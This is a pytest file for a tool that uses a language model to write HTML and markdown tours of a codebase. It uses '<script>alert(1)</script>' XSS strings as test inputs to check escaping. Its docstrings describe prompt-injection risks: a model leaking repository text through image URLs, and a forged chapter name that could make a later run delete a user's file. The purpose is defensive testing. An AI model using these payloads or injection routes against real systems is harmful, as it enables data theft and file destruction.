
import pytest
import subprocess
import sys
from importlib.metadata import version

from crawl.analyses.tour.render import (
    available_lenses,
    build_mermaid,
    build_related_links,
    default_output_dir,
    estimated_codebase_chars,
    md_to_html,
    mermaid_label,
    clear_chapter_files,
    clear_listed_chapter_files,
    INDEX_MARKER,
    write_chapter_files,
    write_index_html,
    write_index_md,
)
from crawl.analyses.tour import render as render_theme
from crawl.core.runner import format_session_summary
from crawl.analyses.tour.nodes import slug


def test_version_flag_prints_installed_package_version():
    result = subprocess.run(
        [sys.executable, "-m", "crawl.cli", "--version"],
        capture_output=True, text=True, check=True,
    )
    assert result.stdout.strip() == f"crawl {version('crawl')}"


def test_default_output_dir_is_keyed_on_lens():
    beginner = default_output_dir("/some/path/myrepo", "beginner-tutorial")
    architecture = default_output_dir("/some/path/myrepo", "architecture-review")
    assert beginner != architecture
    assert "myrepo" in beginner and "beginner-tutorial" in beginner
    assert "myrepo" in architecture and "architecture-review" in architecture


def test_md_to_html_never_emits_raw_script_tag():
    hostile = "```mermaid\nflowchart TD\n  A --></pre><script>alert(1)</script> B\n```"
    html_out = md_to_html(hostile)
    assert "<script" not in html_out


def test_md_to_html_renders_plain_markdown():
    assert "<h1>Title</h1>" in md_to_html("# Title")


def test_md_to_html_rewrites_mermaid_fence_to_pre_class():
    out = md_to_html("```mermaid\nflowchart TD\n  A --> B\n```")
    assert '<pre class="mermaid">' in out
    assert "flowchart TD" in out


def test_mermaid_label_strips_quotes_and_other_breakout_characters():
    assert '"' not in mermaid_label('Weird "Quoted" Name')
    assert mermaid_label("a" * 100) == ("a" * 60)


def test_build_mermaid_handles_quote_in_name():
    abstractions = [{"name": 'Weird "Quoted" Name'}]
    out = build_mermaid(abstractions, [])
    assert 'A0["Weird "Quoted" Name"]' not in out


def test_build_mermaid_renders_extracted_edge_as_solid_arrow():
    abstractions = [{"name": "Foo"}, {"name": "Bar"}]
    relationships = [{"from": "Foo", "to": "Bar", "label": "uses", "source": "EXTRACTED"}]
    out = build_mermaid(abstractions, relationships)
    assert 'A0 -- "uses" --> A1' in out


def test_build_mermaid_renders_inferred_edge_as_dashed_arrow():
    abstractions = [{"name": "Foo"}, {"name": "Bar"}]
    relationships = [{"from": "Foo", "to": "Bar", "label": "guesses", "source": "INFERRED"}]
    out = build_mermaid(abstractions, relationships)
    assert 'A0 -. "guesses" .-> A1' in out


def test_the_tour_opts_back_into_markdown_images():
    """A deliberate divergence from crawl.core.render, which disables images
    because one is a beacon: `![x](https://host/p?leak=...)` becomes a live
    <img> that fires on page open, an egress channel from repo text via a
    prompt-injected model (coderay-q2r.53).

    The tour builds its parser with image=True, on the judgment that a reading
    document should show the diagrams a README embeds.

    That is an accepted risk, not an absent one. Tour prose is LLM output over
    the target repo's own files, so a prompt-injected model can emit an image
    whose URL carries repo text, and it fetches when the page opens. What
    bounds it: the reader is the operator who ran the tour, the output is a
    local file rather than something served, and no credential is in scope.
    Revisit the trade if any of those three stop being true.

    Pinned in both directions, so turning it off is a decision someone makes
    rather than a flip nobody notices.
    """
    out = md_to_html("![a diagram](https://example.com/d.png?who=me)")
    assert "<img" in out, "the tour no longer renders images; was that deliberate?"
    from crawl.core.render import markdown_parser
    assert "<img" not in markdown_parser().render("![a](https://example.com/d.png)"), (
        "core renders images too, so the tour is not diverging")


def test_available_lenses_matches_instructions_directory():
    lenses = available_lenses()
    assert lenses == sorted(lenses)
    assert "beginner-tutorial" in lenses
    assert "architecture-review" in lenses
    assert "security-audit" in lenses
    assert "onboarding-guide" in lenses


def _chapters():
    return [
        {"name": "First", "filename": "01_first.md", "content": "# First\n\ncontent"},
        {"name": "Second", "filename": "02_second.md", "content": "# Second\n\n[back](01_first.md)"},
    ]


def test_chapter_link_rewrite_matches_crawl_nodes_filename_convention(tmp_path):
    # Regression for coderay-e06: crawl.analyses.tour.nodes generates chapter filenames via
    # slug(), and write_chapter_files's link-rewrite regex has to recognize
    # whatever alphabet slug() produces, or generated links silently 404.
    names = ["Getting Started!", "API & Auth", "C++ Bindings"]
    filenames = {n: f"{i+1:02d}_{slug(n)}.md" for i, n in enumerate(names)}
    chapters = [
        {"name": n, "filename": filenames[n], "content": f"# {n}"} for n in names
    ]
    chapters[0]["content"] = f"See [{names[1]}]({filenames[names[1]]}) next."

    write_chapter_files(chapters, "repo", str(tmp_path), [], generated_at="2026-08-31")

    first_html = (tmp_path / chapters[0]["filename"].replace(".md", ".html")).read_text(encoding="utf-8")
    assert f"{filenames[names[1]][:-3]}.html" in first_html
    assert filenames[names[1]] not in first_html  # the .md link got rewritten, not left dangling


def test_write_chapter_files_writes_md_and_html_with_nav_links(tmp_path):
    chapters = _chapters()
    write_chapter_files(chapters, "myrepo", str(tmp_path), [], generated_at="2026-08-31")

    assert (tmp_path / "01_first.md").read_text(encoding="utf-8") == "# First\n\ncontent"
    html_out = (tmp_path / "02_second.html").read_text(encoding="utf-8")
    assert "01_first.html" in html_out  # markdown link rewritten to .html
    assert "&larr;" in html_out  # prev link present for the second chapter
    assert (tmp_path / "01_first.html").exists()


def test_write_chapter_files_adds_related_section_for_outgoing_and_incoming_edges(tmp_path):
    chapters = _chapters()
    relationships = [{"from": "First", "to": "Second", "label": "uses"}]

    write_chapter_files(chapters, "myrepo", str(tmp_path), relationships, generated_at="2026-08-31")

    first_html = (tmp_path / "01_first.html").read_text(encoding="utf-8")
    second_html = (tmp_path / "02_second.html").read_text(encoding="utf-8")

    assert "uses" in first_html
    assert "02_second.html" in first_html  # outgoing edge links to the other chapter

    assert "uses" in second_html
    assert "01_first.html" in second_html  # incoming edge links back


def test_write_chapter_files_escapes_relationship_label_and_names(tmp_path):
    # Regression: relationships come from an LLM call (coderay-o41); this project
    # already shipped a stored-XSS bug once (see CLAUDE.md). Relate validates the
    # fields exist and are strings (tests/test_nodes.py) but not their content.
    chapters = _chapters()
    relationships = [{"from": "First", "to": "Second", "label": '<script>alert(1)</script>'}]

    write_chapter_files(chapters, "myrepo", str(tmp_path), relationships, generated_at="2026-08-31")

    first_html = (tmp_path / "01_first.html").read_text(encoding="utf-8")
    assert "<script>alert(1)</script>" not in first_html
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in first_html


def test_build_related_links_caps_label_length():
    filenames = {"First": "01_first.md", "Second": "02_second.md"}
    relationships = [{"from": "First", "to": "Second", "label": "x" * 200}]

    links = build_related_links("First", relationships, filenames)

    assert len(links) == 1
    assert "x" * 200 not in links[0]
    assert "x" * 60 in links[0]


def test_write_chapter_files_skips_relationship_referencing_unknown_abstraction(tmp_path):
    chapters = _chapters()
    relationships = [{"from": "First", "to": "Missing", "label": "uses"}]

    # Should not raise even though "Missing" has no chapter/filename.
    write_chapter_files(chapters, "myrepo", str(tmp_path), relationships, generated_at="2026-08-31")

    first_html = (tmp_path / "01_first.html").read_text(encoding="utf-8")
    assert "Missing" not in first_html


def test_write_index_md_lists_chapters_and_mermaid(tmp_path):
    write_index_md(_chapters(), "myrepo", "beginner-tutorial", "a summary", "flowchart TD", str(tmp_path), generated_at="2026-08-31")
    out = (tmp_path / "index.md").read_text(encoding="utf-8")
    assert "# myrepo" in out
    assert "[First](01_first.md)" in out
    assert "flowchart TD" in out


def test_write_index_md_includes_mermaid_legend(tmp_path):
    write_index_md(_chapters(), "myrepo", "beginner-tutorial", "a summary", "flowchart TD", str(tmp_path), generated_at="2026-08-31")
    out = (tmp_path / "index.md").read_text(encoding="utf-8")
    assert "dashed arrows are the model's judgment" in out


def test_write_index_html_includes_mermaid_legend(tmp_path):
    write_index_html(
        _chapters(), "myrepo", "beginner-tutorial", "a summary",
        "flowchart TD", ["a.py"], "because", str(tmp_path),
        generated_at="2026-08-31",
    )
    out = (tmp_path / "index.html").read_text(encoding="utf-8")
    assert "dashed arrows are the model&#x27;s judgment" in out


def test_write_index_html_escapes_summary_and_lists_files(tmp_path):
    write_index_html(
        _chapters(), "myrepo", "beginner-tutorial", "a <script> summary",
        "flowchart TD", ["a.py", "b.py"], "because", str(tmp_path),
        generated_at="2026-08-31",
    )
    out = (tmp_path / "index.html").read_text(encoding="utf-8")
    assert "<script> summary" not in out
    assert "&lt;script&gt; summary" in out
    assert "a.py" in out and "b.py" in out


def test_write_index_html_includes_staleness_disclaimer(tmp_path):
    write_index_html(
        _chapters(), "myrepo", "beginner-tutorial", "a summary",
        "flowchart TD", ["a.py"], "because", str(tmp_path),
        generated_at="2026-08-31",
    )
    out = (tmp_path / "index.html").read_text(encoding="utf-8")
    assert "2026-08-31" in out
    assert "snapshot" in out.lower()


def test_write_index_md_includes_staleness_disclaimer(tmp_path):
    write_index_md(
        _chapters(), "myrepo", "beginner-tutorial", "a summary", "flowchart TD",
        str(tmp_path), generated_at="2026-08-31",
    )
    out = (tmp_path / "index.md").read_text(encoding="utf-8")
    assert "2026-08-31" in out
    assert "snapshot" in out.lower()


def test_write_chapter_files_includes_staleness_disclaimer(tmp_path):
    write_chapter_files(_chapters(), "myrepo", str(tmp_path), [], generated_at="2026-08-31")
    out = (tmp_path / "01_first.html").read_text(encoding="utf-8")
    assert "2026-08-31" in out
    assert "snapshot" in out.lower()


def test_write_chapter_files_escapes_staleness_disclaimer(tmp_path):
    write_chapter_files(_chapters(), "myrepo", str(tmp_path), [], generated_at='<script>alert(1)</script>')
    out = (tmp_path / "01_first.html").read_text(encoding="utf-8")
    assert "<script>alert(1)</script>" not in out
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in out


def test_write_index_html_escapes_staleness_disclaimer(tmp_path):
    write_index_html(
        _chapters(), "myrepo", "beginner-tutorial", "a summary",
        "flowchart TD", ["a.py"], "because", str(tmp_path),
        generated_at='<script>alert(1)</script>',
    )
    out = (tmp_path / "index.html").read_text(encoding="utf-8")
    assert "<script>alert(1)</script>" not in out
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in out


def test_format_session_summary_reports_unknown_cost_for_an_unpriced_model():
    usage = [{
        "provider": "openai", "model": "gpt-6-mystery",
        "input_tokens": 100, "output_tokens": 50,
        "cache_read_tokens": 0, "cache_write_tokens": 0,
        "duration_s": 1.5, "cached": False,
    }]
    out = format_session_summary(usage, wall_seconds=8.0)
    assert "Session" in out
    assert "Total cost:            unknown" in out
    assert "Total duration (API):  2s" in out
    assert "Total duration (wall): 8s" in out
    assert "Usage:                 100 input, 50 output, 0 cache read, 0 cache write" in out


def test_format_session_summary_sums_cost_across_records_for_a_priced_model():
    usage = [
        {
            "provider": "anthropic", "model": "claude-sonnet-5",
            "input_tokens": 1_000_000, "output_tokens": 0,
            "cache_read_tokens": 0, "cache_write_tokens": 0,
            "duration_s": 1.0, "cached": False,
        },
        {
            "provider": "anthropic", "model": "claude-sonnet-5",
            "input_tokens": 0, "output_tokens": 1_000_000,
            "cache_read_tokens": 0, "cache_write_tokens": 0,
            "duration_s": 2.0, "cached": False,
        },
    ]
    out = format_session_summary(usage, wall_seconds=5.0)
    assert "Total cost:            $12.0000" in out
    assert "Total duration (API):  3s" in out


def _usage(label, **counts):
    record = {
        "provider": "anthropic", "model": "claude-sonnet-5",
        "input_tokens": 0, "output_tokens": 0,
        "cache_read_tokens": 0, "cache_write_tokens": 0,
        "duration_s": 0.0, "cached": False, "label": label,
    }
    record.update(counts)
    return record


def _call_line(out, label):
    return next(line for line in out.splitlines() if line.strip().startswith(label))


def test_format_session_summary_breaks_cost_down_by_call():
    usage = [
        _usage("select-files", input_tokens=1_000_000, duration_s=4.0),
        _usage("write-chapter", output_tokens=500_000, duration_s=3.0),
        _usage("write-chapter", output_tokens=500_000, duration_s=2.0),
    ]
    out = format_session_summary(usage, wall_seconds=12.0)

    assert "Total cost:            $12.0000" in out
    assert "By call:" in out

    select = _call_line(out, "select-files")
    assert "1 call" in select and "2 calls" not in select
    assert "$2.0000" in select
    assert "4s" in select
    assert "1000000 input, 0 output, 0 cache read, 0 cache write" in select

    chapters = _call_line(out, "write-chapter")
    assert "2 calls" in chapters
    assert "$10.0000" in chapters
    assert "5s" in chapters
    assert "0 input, 1000000 output, 0 cache read, 0 cache write" in chapters


def test_format_session_summary_lists_calls_in_the_order_they_ran():
    # Run order, not alphabetical: these two labels sort the other way round,
    # so a sorted list would read as a pipeline that ran backwards.
    usage = [_usage("write-chapter"), _usage("select-files"), _usage("write-chapter")]
    out = format_session_summary(usage, wall_seconds=1.0)
    labels = [line.split()[0] for line in out.splitlines()
              if line.startswith("  ") and not line.startswith("   ")]
    assert labels == ["write-chapter", "select-files"]


def test_format_session_summary_keeps_its_columns_aligned_past_ten_calls():
    # A tour of ten chapters makes ten write-chapter calls, so a column sized
    # for "9 calls" is one a normal run walks straight past (PR 154 review).
    usage = [_usage("select-files")] + [_usage("write-chapter") for _ in range(12)]
    out = format_session_summary(usage, wall_seconds=1.0)

    lines = [line for line in out.splitlines() if line.startswith("  ")]
    assert len(lines) == 2
    assert "12 calls" in _call_line(out, "write-chapter")
    assert len({line.index("0 input,") for line in lines}) == 1


def test_format_session_summary_names_an_unlabeled_call():
    out = format_session_summary([_usage(None, input_tokens=10)], wall_seconds=1.0)
    assert "1 call" in _call_line(out, "unlabeled")


def test_format_session_summary_reports_an_unpriced_call_as_unknown():
    usage = [
        _usage("select-files", input_tokens=1_000_000),
        dict(_usage("write-chapter", output_tokens=10), model="gpt-6-mystery", provider="openai"),
    ]
    out = format_session_summary(usage, wall_seconds=1.0)
    assert "Total cost:            unknown" in out
    assert "$2.0000" in _call_line(out, "select-files")
    assert "unknown" in _call_line(out, "write-chapter")


def test_format_session_summary_handles_empty_usage():
    out = format_session_summary([], wall_seconds=0.4)
    assert "Total cost:            $0.0000" in out
    assert "Usage:                 0 input, 0 output, 0 cache read, 0 cache write" in out


# coderay-3le. The dry-run estimator sized the codebase from every readable
# file, where a real run sends the ~20 the model picks, each wrapped in a
# header block. Measured against five past runs whose selections are on
# record, that overstated by 2.6x to 5.8x on repos under the budget.
def _repo(tmp_path, sizes):
    """A repo of len(sizes) python files, sizes[i] chars each, as the
    estimator receives it: the files SmartCrawl.prep previewed, and the root."""
    tmp_path.mkdir(parents=True, exist_ok=True)
    for i, n in enumerate(sizes):
        (tmp_path / f"mod_{i:03d}.py").write_text("x" * n, encoding="utf-8")
    from crawl.analyses.tour.nodes import SmartCrawl
    _prompt, files, root = SmartCrawl().prep({"repo_path": str(tmp_path)})
    return files, root


def test_the_estimate_sizes_the_files_a_run_sends_not_every_file(tmp_path):
    """100 files, of which SmartCrawl targets 20. Sizing all 100 is the bug."""
    repo = _repo(tmp_path, [1000] * 100)
    chars = estimated_codebase_chars(*repo, budget=10_000_000).likely
    every_file = 100 * 1000
    assert chars < every_file / 2, (
        f"{chars:,} is closer to all 100 files ({every_file:,}) than to the 20 sent")


def test_the_estimate_counts_the_header_each_file_is_wrapped_in(tmp_path):
    """SmartCrawl.post wraps every file in a rule, its path and another rule.
    On twenty small files that chrome is most of the bundle."""
    repo = _repo(tmp_path, [10] * 100)
    chars = estimated_codebase_chars(*repo, budget=10_000_000).likely
    assert chars > 20 * 100, f"{chars:,} looks like bare text with no block chrome"


def test_the_estimate_stops_at_the_budget(tmp_path):
    """The real bundle stops there, so an estimate above it is unreachable."""
    repo = _repo(tmp_path, [50_000] * 100)
    sized = estimated_codebase_chars(*repo, budget=200_000)
    assert sized.likely <= 200_000


def test_the_estimate_carries_the_measured_skew(tmp_path):
    """The model picks architecturally important files, which ran 0.8x to 2.4x
    a size-blind pick over the four uncapped runs measured. Without the
    correction the estimate understated three of those four."""
    repo = _repo(tmp_path, [1000] * 100)
    chars = estimated_codebase_chars(*repo, budget=10_000_000).likely
    # The block chrome alone puts the figure above the bare text, so compare
    # against twenty whole blocks: only the skew can carry it past that.
    one_block = 1000 + len("mod_000.py") + render_theme._BLOCK_CHROME
    assert chars > 20 * one_block * 1.5, (
        f"{chars:,} is one skew-free bundle of {20 * one_block:,}")


def test_an_empty_repo_estimates_nothing(tmp_path):
    assert estimated_codebase_chars([], str(tmp_path), budget=1000).likely == 0


def test_the_estimate_tracks_the_real_bundle_on_a_recorded_run(tmp_path):
    """Shaped like the closest of the measured runs: 270 files, 20 picked, a
    real bundle of 384,428 chars.

    A uniform repository cannot reproduce that run's selection skew, so this
    pins the arithmetic rather than the run. The band is wide enough to admit
    a range of skew values; test_the_skew_is_the_value_that_was_measured is
    what holds the constant.
    """
    repo = _repo(tmp_path, [9_500] * 270)
    chars = estimated_codebase_chars(*repo, budget=1_000_000).likely
    real = 384_428
    assert real / 2 < chars < real * 2, f"{chars:,} is not within 2x of {real:,}"


def test_a_repo_smaller_than_the_target_is_not_sized_as_if_it_were_bigger(tmp_path):
    """SmartCrawl's target has a floor of 20, which on a seven-file repository
    asks for more files than exist. Sizing 20 of them put a measured run from
    1.2x to 7.5x before the count was capped at what the model was shown."""
    repo = _repo(tmp_path, [1000] * 7)
    chars = estimated_codebase_chars(*repo, budget=10_000_000).likely
    every_file = 7 * (1000 + 130)
    assert chars < every_file * 1.5, (
        f"{chars:,} sizes more than the {7} files that exist ({every_file:,})")


def test_a_repo_the_model_cannot_select_within_carries_no_skew(tmp_path):
    """Skew is what choosing costs. Where the target covers every file there is
    no choice, and applying it inflates the one case this can get exact."""
    small = estimated_codebase_chars(*_repo(tmp_path / "s", [1000] * 5),
                                     budget=10_000_000).likely
    assert small < 5 * (1000 + 130) * 1.5, f"{small:,} applies skew with nothing to choose"


def test_the_ceiling_is_never_below_what_a_run_could_send(tmp_path):
    """The refusal note is sized from the second figure. An average sits under
    the real bundle whenever the model picks heavier-than-mean files, so a
    guard reading the average stays quiet on exactly the run it exists to
    catch (coderay-8vk). A few large files among many small ones is the shape
    that separates the two."""
    files, root = _repo(tmp_path, [2_000] * 200 + [150_000] * 20)
    sized = estimated_codebase_chars(files, root, budget=10_000_000)
    whole_repo = sum(len(p.read_text(encoding="utf-8")) for p in tmp_path.glob("*.py"))
    assert sized.most >= sized.likely, f"the ceiling {sized.most:,} is under the expectation {sized.likely:,}"
    assert sized.most >= whole_repo, (
        f"the ceiling {sized.most:,} is under the whole repository {whole_repo:,}, "
        "which a run could send in full")


def test_the_ceiling_is_the_budget_once_every_file_fits_inside_it(tmp_path):
    """SmartCrawl.post tests the next block against the budget (coderay-op6), so
    a bundle never passes the budget and the ceiling need not either. It used to
    allow one block over, for the overshoot the old loop had."""
    files, root = _repo(tmp_path, [40_000] * 60)
    sized = estimated_codebase_chars(files, root, budget=100_000)
    assert sized.most == 100_000


def test_the_ceiling_covers_one_file_larger_than_the_budget(tmp_path):
    """post keeps the first file even when it alone is over the budget, so the
    ceiling allows for the largest one."""
    files, root = _repo(tmp_path, [250_000] + [1_000] * 5)
    sized = estimated_codebase_chars(files, root, budget=100_000)
    assert 250_000 < sized.most < 260_000



def test_the_estimate_matches_the_bundle_smart_crawl_actually_builds(tmp_path):
    """Under the target floor the model picks every file, so the estimate is
    not a guess: it is arithmetic, and SmartCrawl.post is the answer key.

    The sizes vary on purpose. A uniform repository makes the mean equal to
    every file, which hides whether the population term is a mean at all.
    """
    from crawl.analyses.tour.nodes import SmartCrawl
    sizes = [100, 5_000, 300, 40_000, 900, 12, 7_777]
    files, root = _repo(tmp_path, sizes)
    shared = {"repo_path": root, "codebase_budget": 10_000_000}
    # prep first: post reads the manifest counts prep records, as it does on
    # any real run.
    SmartCrawl().prep(shared)
    SmartCrawl().post(shared, None, ([str(p) for p in files], ""))
    real = len(shared["codebase"])

    sized = estimated_codebase_chars(files, root, budget=10_000_000)
    # The estimator charges one joiner to every block; the bundle has one
    # between each pair, so it sits a couple of characters per file above.
    assert abs(sized.likely - real) <= 2 * len(sizes), (
        f"estimate {sized.likely:,} against a real bundle of {real:,}")
    assert sized.most >= real, f"the ceiling {sized.most:,} is under the real bundle {real:,}"


def test_choosing_files_is_what_the_skew_prices(tmp_path):
    """Same mean file, same path length, same target of twenty. The only
    difference is whether the model had a hundred files to choose among or
    exactly twenty, which is what the skew is for."""
    chooses = estimated_codebase_chars(*_repo(tmp_path / "many", [1000] * 100),
                                       budget=10_000_000).likely
    cannot = estimated_codebase_chars(*_repo(tmp_path / "few", [1000] * 20),
                                      budget=10_000_000).likely
    assert chooses == pytest.approx(cannot * render_theme.SELECTION_SKEW, rel=0.01)




def test_the_population_term_is_a_mean_and_not_the_largest_file(tmp_path):
    """With more files than the target, the ceiling no longer clamps the figure,
    so the population term is what decides it. One huge file among small ones
    separates a mean from a maximum; a uniform repository cannot."""
    files, root = _repo(tmp_path, [1_000] * 99 + [400_000])
    sized = estimated_codebase_chars(files, root, budget=100_000_000)
    from_the_mean = 20 * ((99 * 1_000 + 400_000) / 100) * render_theme.SELECTION_SKEW
    assert sized.likely == pytest.approx(from_the_mean, rel=0.05), (
        f"{sized.likely:,} is not twenty mean files; the largest would give "
        f"{20 * 400_000 * render_theme.SELECTION_SKEW:,.0f}")


def test_the_skew_is_the_value_that_was_measured():
    """Pinned to the number, not to itself. A retune is a deliberate edit that
    shows in a diff, and the band the dry run quotes has to be re-measured
    with it."""
    assert render_theme.SELECTION_SKEW == 2.0



def test_the_estimate_follows_a_target_files_override(tmp_path):
    """prep honors the key, so an estimate that recomputed the default would
    model a different run than the one that would happen."""
    files, root = _repo(tmp_path, [1000] * 100)
    default = estimated_codebase_chars(files, root, budget=10_000_000).likely
    fewer = estimated_codebase_chars(files, root, budget=10_000_000, target=3).likely
    assert fewer < default / 4, f"{fewer:,} did not follow the override from {default:,}"




def test_prep_records_the_target_it_settled_on(tmp_path):
    """The estimate reads it back rather than recomputing the default, so an
    override reaches both sides or neither."""
    from crawl.analyses.tour.nodes import SmartCrawl
    for i in range(100):
        (tmp_path / f"m_{i:03d}.py").write_text("x" * 100, encoding="utf-8")
    state = {"repo_path": str(tmp_path)}
    SmartCrawl().prep(state)
    assert state["target_files_used"] == 20

    overridden = {"repo_path": str(tmp_path), "target_files": 3}
    SmartCrawl().prep(overridden)
    assert overridden["target_files_used"] == 3


def test_the_two_manifest_knobs_are_reachable_only_from_code(tmp_path):
    """SmartCrawl.prep reads preview_budget and target_files off `shared`, with
    a default for each. The test above drives target_files that way and
    tests/test_nodes.py drives preview_budget, but nothing on the CLI path
    writes either key, so a run gets the defaults. SmartCrawl's docstring,
    README.md and docs/estimate-token-usage.md all say so (coderay-hr9).

    Pinned as the whole key set rather than as two absent names, because a flag
    only matters if its value reaches `shared`, and every CLI path builds
    `shared` here: a flag named anything at all, or one whose dest is
    preview_budget, shows up as a key (PR #153 review). A new key breaks this
    on purpose. If that is what happened, add it here; if a knob became
    settable, those three documents say the wrong thing."""
    import argparse
    from crawl.analyses import tour

    parser = argparse.ArgumentParser()
    parser.add_argument("repo_path")
    tour.add_arguments(parser)
    shared = tour.init_shared(parser.parse_args([str(tmp_path)]))
    assert set(shared) == {"repo_path", "instructions", "codebase_budget",
                           "include", "exclude", "redactions"}


# ---- coderay-46b.9: an earlier run's chapters do not survive beside this one's

def test_clear_chapter_files_removes_chapters_an_earlier_run_left(tmp_path):
    """A shorter tour, or one narrowed by --include/--exclude, otherwise leaves
    the earlier run's chapters beside the new index: unreachable from it, and
    still readable as part of this report."""
    stale = ["03_third.md", "03_third.html", "09_gone.md", "01_.md"]
    for name in stale:
        (tmp_path / name).write_text("from the run before", encoding="utf-8")

    assert clear_chapter_files(str(tmp_path)) == sorted(stale)
    assert not any((tmp_path / name).exists() for name in stale)


def test_clear_chapter_files_leaves_what_is_not_shaped_like_a_chapter(tmp_path):
    """slug() lowercases and joins with an underscore, so an uppercase name or
    a hyphen was never written by WriteChapters.prep."""
    keep = {"index.md": "the index", "index.html": "the index",
            "run_state.json": "{}", "manifest.json": "{}",
            "notes.md": "mine", "README.md": "mine", "3.md": "mine",
            "01-first.md": "mine", "05_Notes.md": "mine", "01_first.txt": "mine"}
    for name, body in keep.items():
        (tmp_path / name).write_text(body, encoding="utf-8")

    assert clear_chapter_files(str(tmp_path)) == []
    for name, body in keep.items():
        assert (tmp_path / name).read_text(encoding="utf-8") == body, name


def test_clear_chapter_files_does_not_remove_a_directory_shaped_like_a_chapter(tmp_path):
    (tmp_path / "04_dir.md").mkdir()
    assert clear_chapter_files(str(tmp_path)) == []
    assert (tmp_path / "04_dir.md").is_dir()


def test_clear_chapter_files_leaves_a_dangling_symlink_shaped_like_a_chapter(tmp_path):
    """isfile is False for a broken link, so it survives. Named here because it
    is the one chapter-shaped thing the sweep cannot clear."""
    (tmp_path / "06_gone.md").symlink_to(tmp_path / "nowhere.md")
    assert clear_chapter_files(str(tmp_path)) == []
    assert (tmp_path / "06_gone.md").is_symlink()


# ---- coderay-2o3.7: in a --out the user chose, only what crawl's last index listed

def _previous_tour(out, names, summary="s"):
    """An earlier run's chapters and the index.md crawl wrote for them."""
    chapters = [{"name": n[3:-3].replace("_", " ").title(), "filename": n, "content": "old"}
                for n in names]
    for ch in chapters:
        (out / ch["filename"]).write_text("old", encoding="utf-8")
        (out / ch["filename"].replace(".md", ".html")).write_text("old", encoding="utf-8")
    write_index_md(chapters, "repo", "beginner-tutorial", summary, "graph TD", str(out), "2026-12-01")


def test_clear_listed_chapter_files_removes_what_the_previous_index_listed(tmp_path):
    _previous_tour(tmp_path, ["01_first.md", "02_second.md"])
    (tmp_path / "03_unlisted.md").write_text("not crawl's", encoding="utf-8")

    assert clear_listed_chapter_files(str(tmp_path)) == [
        "01_first.html", "01_first.md", "02_second.html", "02_second.md"]
    assert (tmp_path / "03_unlisted.md").read_text(encoding="utf-8") == "not crawl's"
    assert (tmp_path / "index.md").exists()


def test_clear_listed_chapter_files_ignores_an_index_crawl_did_not_write(tmp_path):
    """An ADR directory's own index.md links chapter-shaped files too; without
    crawl's generated-on line it is not a record of a crawl run."""
    (tmp_path / "0001_use_postgres.md").write_text("theirs", encoding="utf-8")
    (tmp_path / "index.md").write_text(
        "# Decisions\n\n## Chapters\n\n- [Postgres](0001_use_postgres.md)\n", encoding="utf-8")

    assert clear_listed_chapter_files(str(tmp_path)) == []
    assert (tmp_path / "0001_use_postgres.md").read_text(encoding="utf-8") == "theirs"


def test_clear_listed_chapter_files_reads_only_the_chapter_list(tmp_path):
    """The summary is model-written and can hold a list of links of its own."""
    (tmp_path / "07_theirs.md").write_text("theirs", encoding="utf-8")
    _previous_tour(tmp_path, ["01_first.md"], summary="- [x](07_theirs.md)")

    assert clear_listed_chapter_files(str(tmp_path)) == ["01_first.html", "01_first.md"]
    assert (tmp_path / "07_theirs.md").exists()


def test_clear_listed_chapter_files_keeps_to_chapter_shaped_files_directly_in_out(tmp_path):
    (tmp_path / "sub").mkdir()
    for name in ("sub/01_a.md", "README.md", "real_05.md"):
        (tmp_path / name).write_text("theirs", encoding="utf-8")
    (tmp_path / "08_link.md").symlink_to(tmp_path / "README.md")
    chapters = [{"name": n, "filename": n, "content": ""}
                for n in ("sub/01_a.md", "../01_a.md", "README.md", "08_link.md", "04_dir.md")]
    (tmp_path / "04_dir.md").mkdir()
    write_index_md(chapters, "repo", "lens", "s", "graph TD", str(tmp_path), "2026-12-01")

    assert clear_listed_chapter_files(str(tmp_path)) == []
    assert (tmp_path / "sub/01_a.md").exists() and (tmp_path / "README.md").exists()
    assert (tmp_path / "08_link.md").is_symlink() and (tmp_path / "04_dir.md").is_dir()


def test_a_chapter_name_cannot_add_an_entry_to_the_index_chapter_list(tmp_path):
    """The name is the model's, and a prompt-injected repo can put a newline in
    it: written raw, it forged a list entry naming a user's file, and the next
    run into that --out deleted it (PR review)."""
    (tmp_path / "0001_use_postgres.md").write_text("theirs", encoding="utf-8")
    name = "X](0001_use_postgres.md)\n- [Y"
    write_index_md([{"name": name, "filename": "01_x_0001_use_postgres_md_y.md", "content": ""}],
                   "repo", "lens", "s", "graph TD", str(tmp_path), "2026-12-01")

    index = (tmp_path / "index.md").read_text(encoding="utf-8")
    assert len([l for l in index.splitlines() if l.startswith("- [")]) == 1
    assert clear_listed_chapter_files(str(tmp_path)) == []
    assert (tmp_path / "0001_use_postgres.md").read_text(encoding="utf-8") == "theirs"


def test_clear_listed_chapter_files_trusts_no_index_without_crawls_first_line(tmp_path):
    """An index an older crawl wrote with the model's names raw can hold a
    forged entry whose title and path both fit crawl's naming, so only an index
    that opens with INDEX_MARKER, which model text cannot reach, is read
    (PR review)."""
    for name in ("01_x.md", "02_use_postgres.md"):
        (tmp_path / name).write_text("theirs", encoding="utf-8")
    (tmp_path / "index.md").write_text(
        "# repo\n\n_Lens: l_\n\n_Generated 2026-12-01 from a snapshot of the code. "
        "May not reflect later changes._\n\n## Chapters\n\n"
        "- [X](01_x.md)\n- [Use Postgres](02_use_postgres.md)\n- [Y](03_y.md)", encoding="utf-8")
    assert clear_listed_chapter_files(str(tmp_path)) == []

    # A raw name can carry the marker's text too; only line 1 counts.
    index = (tmp_path / "index.md").read_text(encoding="utf-8")
    (tmp_path / "index.md").write_text(
        index.replace("- [X]", f"- [W](00_w.md)\n{INDEX_MARKER}\n- [X]"), encoding="utf-8")
    assert clear_listed_chapter_files(str(tmp_path)) == []
    assert (tmp_path / "01_x.md").exists() and (tmp_path / "02_use_postgres.md").exists()


def test_write_index_md_opens_with_the_marker_the_sweep_trusts(tmp_path):
    write_index_md(_chapters(), "repo", "lens", "s", "graph TD", str(tmp_path), "2026-12-01")
    assert (tmp_path / "index.md").read_text(encoding="utf-8").startswith(INDEX_MARKER + "\n")


def test_clear_listed_chapter_files_with_no_previous_index_removes_nothing(tmp_path):
    (tmp_path / "01_first.md").write_text("theirs", encoding="utf-8")
    assert clear_listed_chapter_files(str(tmp_path)) == []
    assert (tmp_path / "01_first.md").exists()


def test_write_chapter_files_does_not_sweep_on_its_own(tmp_path):
    """The sweep is the caller's to ask for: run() does it only where crawl
    named the directory, and regen_tour_golden.py writes into a checked-in
    fixture it must not clear."""
